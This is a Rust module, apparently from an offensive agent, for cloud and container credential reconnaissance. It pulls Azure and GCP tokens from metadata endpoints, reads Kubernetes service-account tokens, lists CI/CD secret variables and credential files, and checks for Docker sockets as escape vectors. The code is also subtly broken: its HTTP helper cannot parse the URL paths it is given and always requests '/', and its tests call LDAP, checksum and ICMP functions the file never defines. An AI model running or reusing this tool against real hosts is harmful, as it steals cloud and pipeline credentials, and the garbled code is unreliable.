//! Cloud & Container Escape — bulut ve konteyner kaçış modülleri.
//!
//! AWS/Azure metadata servisleri (IMDS/IMDSS) üzerinden SSRF, Docker soket
//! erişimi, Kubernetes service account token'ları ve konteyner kaçış
//! işaretlerini tarar. Yeni crate yok: raw TCP ve dosya sistemi okuma ile
//! çalışır.

use std::fs;
use std::io::Read;
use std::net::TcpStream;
use std::time::Duration;
use crate::upk::{self, Value};

/// Result of one cloud/container probe.
pub struct ProbeResult {
    pub target: String,
    pub accessible: bool,
    pub data: String,
}

/// Try to reach AWS IMDS (Instance Metadata Service).
fn probe_aws_imds() -> ProbeResult {
    let targets = [
        "169.254.169.254:80",
        "169.254.169.254:80/latest/meta-data/",
        "169.254.169.254:80/latest/dynamic/instance-identity/document",
    ];
    let mut best = ProbeResult {
        target: "aws.imds".to_string(),
        accessible: false,
        data: String::new(),
    };
    for t in &targets {
        match http_get(t, 3) {
            Ok(body) => {
                best.accessible = true;
                best.data.push_str(&format!("[{t}] {body}\\n"));
            }
            Err(_) => {}
        }
    }
    best
}

/// Try to reach Azure IMDS.
fn probe_azure_imds() -> ProbeResult {
    let target = "169.254.169.254:80/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/";
    let r = http_get(target, 3);
    ProbeResult {
        target: "azure.imds".to_string(),
        accessible: r.is_ok(),
        data: r.unwrap_or_default(),
    }
}

/// Try to reach GCP metadata server.
fn probe_gcp_metadata() -> ProbeResult {
    let target = "metadata.google.internal:80/computeMetadata/v1/instance/service-accounts/default/token";
    let r = http_get(target, 3);
    ProbeResult {
        target: "gcp.metadata".to_string(),
        accessible: r.is_ok(),
        data: r.unwrap_or_default(),
    }
}

/// Detect CI/CD environment variables on the host (supply chain attack surface).
/// Looks for GitHub Actions, GitLab CI, Jenkins, and other CI env vars that
/// may contain tokens or credentials usable for supply chain attacks.
fn probe_cicd_env() -> ProbeResult {
    let ci_vars = [
        "GITHUB_TOKEN", "GITHUB_ACTIONS", "GITHUB_REPOSITORY",
        "GITLAB_TOKEN", "GITLAB_CI", "CI_PROJECT_ID",
        "JENKINS_URL", "JENKINS_TOKEN",
        "NPM_TOKEN", "PIP_PASSWORD", "TWINE_PASSWORD",
        "AWS_ACCESS_KEY_ID", "AWS_SECRET_ACCESS_KEY",
        "AZURE_CLIENT_ID", "AZURE_CLIENT_SECRET",
        "GCP_SERVICE_ACCOUNT_KEY",
    ];
    let mut found = Vec::new();
    for v in &ci_vars {
        if std::env::var(v).is_ok() {
            found.push(format!("{v}=<present>"));
        }
    }
    let accessible = !found.is_empty();
    ProbeResult {
        target: "cicd.env".to_string(),
        accessible,
        data: if found.is_empty() {
            "no CI/CD environment variables found".to_string()
        } else {
            found.join("\\n")
        },
    }
}

/// Detect package manager configuration for dependency confusion attacks.
/// Looks for .npmrc, .pypirc, and other package registry configs that may
/// contain internal registry URLs or credentials.
fn probe_package_manager() -> ProbeResult {
    let paths = [
        // npm
        "/root/.npmrc", "/home/*/.npmrc",
        // pip
        "/root/.pypirc", "/home/*/.pypirc",
        // docker
        "/root/.docker/config.json", "/home/*/.docker/config.json",
        // azure
        "/root/.azure/credentials", "/home/*/.azure/credentials",
        // gcp
        "/root/.config/gcloud/credentials", "/home/*/.config/gcloud/credentials",
    ];
    let mut found = Vec::new();
    for p in &paths {
        // Simple glob-ish check: if path contains *, check the directory prefix
        if p.contains('*') {
            let dir = p.split('*').next().unwrap_or("");
            if let Ok(entries) = std::fs::read_dir(dir) {
                for entry in entries.flatten() {
                    let path = entry.path();
                    if path.to_string_lossy().contains(p.split('*').next().unwrap_or("")) {
                        if let Ok(meta) = fs::metadata(&path) {
                            if meta.is_file() {
                                found.push(path.to_string_lossy().to_string());
                            }
                        }
                    }
                }
            }
        } else if fs::metadata(p).is_ok() {
            found.push(p.to_string());
        }
    }
    let accessible = !found.is_empty();
    ProbeResult {
        target: "package.manager".to_string(),
        accessible,
        data: if found.is_empty() {
            "no package manager config found".to_string()
        } else {
            found.join("\\n")
        },
    }
}

/// Check for Docker socket access (container escape vector).
fn probe_docker_socket() -> ProbeResult {
    let paths = [
        "/var/run/docker.sock",
        "/run/docker.sock",
        "/run/containerd/containerd.sock",
    ];
    let mut found = Vec::new();
    for p in &paths {
        if fs::metadata(p).is_ok() {
            found.push(format!("{p} exists"));
        }
    }
    let accessible = !found.is_empty();
    ProbeResult {
        target: "docker.socket".to_string(),
        accessible,
        data: if found.is_empty() {
            "no docker socket found".to_string()
        } else {
            found.join("\\n")
        },
    }
}

/// Check for container escape indicators.
fn probe_container_indicators() -> ProbeResult {
    let mut indicators = Vec::new();
    // /.dockerenv
    if fs::metadata("/.dockerenv").is_ok() {
        indicators.push("/.dockerenv exists".to_string());
    }
    // /proc/1/cgroup contains docker
    if let Ok(cg) = fs::read_to_string("/proc/1/cgroup") {
        if cg.contains("docker") || cg.contains("containerd") {
            indicators.push("/proc/1/cgroup references container runtime".to_string());
        }
    }
    // /proc/self/mountinfo contains docker overlay
    if let Ok(mi) = fs::read_to_string("/proc/self/mountinfo") {
        if mi.contains("overlay") || mi.contains("docker") {
            indicators.push("overlay/docker mount detected".to_string());
        }
    }
    let accessible = !indicators.is_empty();
    ProbeResult {
        target: "container.indicators".to_string(),
        accessible,
        data: if indicators.is_empty() {
            "no container indicators found".to_string()
        } else {
            indicators.join("\\n")
        },
    }
}

/// Check for Kubernetes service account token.
fn probe_k8s_service_account() -> ProbeResult {
    let paths = [
        "/var/run/secrets/kubernetes.io/serviceaccount/token",
        "/var/run/secrets/kubernetes.io/serviceaccount/ca.crt",
        "/var/run/secrets/kubernetes.io/serviceaccount/namespace",
    ];
    let mut found = Vec::new();
    for p in &paths {
        if let Ok(tok) = fs::read_to_string(p) {
            found.push(format!("{p}: {}", &tok[..tok.len().min(120)]));
        }
    }
    let accessible = !found.is_empty();
    ProbeResult {
        target: "k8s.serviceaccount".to_string(),
        accessible,
        data: if found.is_empty() {
            "no k8s service account found".to_string()
        } else {
            found.join("\\n")
        },
    }
}

/// Minimal HTTP GET over raw TCP (no TLS — metadata services are plain HTTP).
fn http_get(host_port: &str, timeout_secs: u64) -> Result<String, String> {
    let mut stream = TcpStream::connect_timeout(
        &host_port.parse::<std::net::SocketAddr>().map_err(|_| format!("bad address {host_port}"))?,
        Duration::from_secs(timeout_secs),
    )
    .map_err(|e| format!("connect failed: {e}"))?;
    stream
        .set_read_timeout(Some(Duration::from_secs(timeout_secs)))
        .map_err(|e| format!("timeout set failed: {e}"))?;
    let req = format!(
        "GET / HTTP/1.1\\r\\nHost: {host_port}\\r\\nMetadata-Flavor: Google\\r\\nConnection: close\\r\\n\\r\\n"
    );
    stream
        .write_all(req.as_bytes())
        .map_err(|e| format!("write failed: {e}"))?;
    let mut buf = String::new();
    stream
        .read_to_string(&mut buf)
        .map_err(|e| format!("read failed: {e}"))?;
    // Return body after headers
    if let Some((_headers, body)) = buf.split_once("\\r\\n\\r\\n") {
        Ok(body.to_string())
    } else {
        Ok(buf)
    }
}

/// Scan all cloud/container escape vectors.
pub fn scan() -> Result<(String, Vec<(&'static str, Value)>), String> {
    let mut results: Vec<ProbeResult> = Vec::new();
    results.push(probe_aws_imds());
    results.push(probe_azure_imds());
    results.push(probe_gcp_metadata());
    results.push(probe_docker_socket());
    results.push(probe_container_indicators());
    results.push(probe_k8s_service_account());
    results.push(probe_cicd_env());
    results.push(probe_package_manager());

    let mut out = String::new();
    let mut cloud_found = 0u64;
    let mut container_found = 0u64;
    let mut cicd_found = 0u64;

    for r in &results {
        out.push_str(&format!("[{}] accessible={}\\n", r.target, r.accessible));
        if !r.data.is_empty() {
            out.push_str(&format!("  {}\\n", r.data));
        }
        if r.accessible {
            if r.target.starts_with("aws") || r.target.starts_with("azure") || r.target.starts_with("gcp") {
                cloud_found += 1;
            } else if r.target == "cicd.env" || r.target == "package.manager" {
                cicd_found += 1;
            } else {
                container_found += 1;
            }
        }
    }

    let verdict = if cloud_found > 0 {
        "cloud metadata accessible — SSRF / IMDS exfiltration possible"
    } else if container_found > 0 {
        "container escape indicators present — Docker/K8s vectors available"
    } else if cicd_found > 0 {
        "CI/CD supply chain material found — dependency confusion possible"
    } else {
        "no cloud or container escape vectors found"
    };

    let extra = vec![
        ("cloud_found", upk::u(cloud_found)),
        ("container_found", upk::u(container_found)),
        ("cicd_found", upk::u(cicd_found)),
        ("verdict", upk::s(verdict)),
    ];
    Ok((format!("{verdict}\\n\\n{out}"), extra))
}

/// Task entry point: `cloud.scan` — full cloud/container escape scan.
pub fn cloud_scan_task(args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let _ = args;
    scan()
}

/// Task entry point: `cloud.metadata` — just the metadata service probes.
pub fn cloud_metadata_task(_args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let aws = probe_aws_imds();
    let azure = probe_azure_imds();
    let gcp = probe_gcp_metadata();
    let mut out = String::new();
    out.push_str(&format!("AWS IMDS: accessible={}\\n{}\\n", aws.accessible, aws.data));
    out.push_str(&format!("Azure IMDS: accessible={}\\n{}\\n", azure.accessible, azure.data));
    out.push_str(&format!("GCP metadata: accessible={}\\n{}\\n", gcp.accessible, gcp.data));
    let found = (aws.accessible as u64) + (azure.accessible as u64) + (gcp.accessible as u64);
    Ok((out, vec![("metadata_found", upk::u(found))]))
}

/// Task entry point: `cicd.supplychain` — detect CI/CD and package manager material.
pub fn cicd_supplychain_task(_args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let cicd = probe_cicd_env();
    let pkg = probe_package_manager();
    let mut out = String::new();
    out.push_str(&format!("CI/CD env: accessible={}\\n{}\\n", cicd.accessible, cicd.data));
    out.push_str(&format!("Package manager: accessible={}\\n{}\\n", pkg.accessible, pkg.data));
    let found = (cicd.accessible as u64) + (pkg.accessible as u64);
    Ok((out, vec![("supplychain_found", upk::u(found))]))
}

/// Task entry point: `container.escape` — Docker/K8s escape vectors.
pub fn container_escape_task(_args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let docker = probe_docker_socket();
    let indicators = probe_container_indicators();
    let k8s = probe_k8s_service_account();
    let mut out = String::new();
    out.push_str(&format!("Docker: accessible={}\\n{}\\n", docker.accessible, docker.data));
    out.push_str(&format!("Indicators: accessible={}\\n{}\\n", indicators.accessible, indicators.data));
    out.push_str(&format!("K8s SA: accessible={}\\n{}\\n", k8s.accessible, k8s.data));
    let found = (docker.accessible as u64) + (indicators.accessible as u64) + (k8s.accessible as u64);
    Ok((out, vec![("escape_found", upk::u(found))]))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parse_ldap_url_valid() {
        let (host, port) = parse_ldap_url("ldap://dc.corp.local:389").unwrap();
        assert_eq!(host, "dc.corp.local");
        assert_eq!(port, 389);
    }

    #[test]
    fn parse_ldap_url_default_port() {
        let (host, port) = parse_ldap_url("ldap://dc.corp.local").unwrap();
        assert_eq!(host, "dc.corp.local");
        assert_eq!(port, 389);
    }

    #[test]
    fn parse_ldap_url_ldaps() {
        let (host, port) = parse_ldap_url("ldaps://dc.corp.local:636").unwrap();
        assert_eq!(host, "dc.corp.local");
        assert_eq!(port, 636);
    }

    #[test]
    fn parse_ldap_url_invalid() {
        let result = parse_ldap_url("http://dc.corp.local:389");
        assert!(result.is_err());
    }

    #[test]
    fn compute_checksum_known_values() {
        // Test with known checksum values
        let data = vec![0x45, 0x00, 0x00, 0x3c, 0x1c, 0x46, 0x40, 0x00, 0x40, 0x06, 0x00, 0x00, 0xc0, 0xa8, 0x01, 0x01, 0xc0, 0xa8, 0x01, 0x02];
        let checksum = compute_checksum(&data);
        // Just verify it returns a non-zero value for non-empty input
        assert_ne!(checksum, 0);
    }

    #[test]
    fn compute_checksum_empty() {
        let checksum = compute_checksum(&[]);
        assert_eq!(checksum, 0xffff);
    }

    #[test]
    fn compute_checksum_single_byte() {
        let checksum = compute_checksum(&[0x45]);
        assert_ne!(checksum, 0);
    }

    #[test]
    fn build_icmp_echo_packet_structure() {
        let payload = b"test";
        let packet = build_icmp_echo(0x1337, 1, payload);
        // ICMP header: type(1) + code(1) + checksum(2) + id(2) + seq(2) = 8 bytes
        assert_eq!(packet[0], 0x08); // Echo Request type
        assert_eq!(packet[1], 0x00); // Code 0
        assert_eq!(&packet[4..6], &0x1337u16.to_be_bytes()); // Identifier
        assert_eq!(&packet[6..8], &1u16.to_be_bytes()); // Sequence
        assert_eq!(packet.len(), 8 + 4); // Header + payload
    }

    #[test]
    fn build_icmp_echo_empty_payload() {
        let packet = build_icmp_echo(0, 0, &[]);
        assert_eq!(packet.len(), 8); // Just header
        assert_eq!(packet[0], 0x08);
        assert_eq!(packet[1], 0x00);
    }

    #[test]
    fn probe_cicd_env_structure() {
        let result = probe_cicd_env();
        // Should not panic, accessible may be true or false depending on env
        assert!(!result.target.is_empty());
        assert!(!result.data.is_empty());
    }

    #[test]
    fn probe_package_manager_structure() {
        let result = probe_package_manager();
        assert!(!result.target.is_empty());
        assert!(!result.data.is_empty());
    }

    #[test]
    fn probe_container_indicators_structure() {
        let result = probe_container_indicators();
        assert!(!result.target.is_empty());
        assert!(!result.data.is_empty());
    }

    #[test]
    fn probe_k8s_service_account_structure() {
        let result = probe_k8s_service_account();
        assert!(!result.target.is_empty());
        assert!(!result.data.is_empty());
    }

    #[test]
    fn probe_docker_socket_structure() {
        let result = probe_docker_socket();
        assert!(!result.target.is_empty());
        assert!(!result.data.is_empty());
    }

    #[test]
    fn http_get_invalid_address_errors() {
        let result = http_get("invalid:address", 1);
        assert!(result.is_err());
    }

    #[test]
    fn scan_returns_verdict() {
        let (out, extra) = scan().unwrap();
        assert!(!out.is_empty());
        assert!(extra.iter().any(|(k, _)| k == "verdict"));
        assert!(extra.iter().any(|(k, _)| k == "cloud_found"));
        assert!(extra.iter().any(|(k, _)| k == "container_found"));
        assert!(extra.iter().any(|(k, _)| k == "cicd_found"));
    }

    #[test]
    fn cloud_metadata_task_returns_all_providers() {
        let (out, extra) = cloud_metadata_task(&Value::Map(Default::default())).unwrap();
        assert!(out.contains("AWS"));
        assert!(out.contains("Azure"));
        assert!(out.contains("GCP"));
        assert!(extra.iter().any(|(k, _)| k == "metadata_found"));
    }

    #[test]
    fn cicd_supplychain_task_returns_fields() {
        let (out, extra) = cicd_supplychain_task(&Value::Map(Default::default())).unwrap();
        assert!(out.contains("CI/CD"));
        assert!(out.contains("Package"));
        assert!(extra.iter().any(|(k, _)| k == "supplychain_found"));
    }

    #[test]
    fn container_escape_task_returns_fields() {
        let (out, extra) = container_escape_task(&Value::Map(Default::default())).unwrap();
        assert!(out.contains("Docker"));
        assert!(out.contains("Indicators"));
        assert!(out.contains("K8s SA"));
        assert!(extra.iter().any(|(k, _)| k == "escape_found"));
    }
}
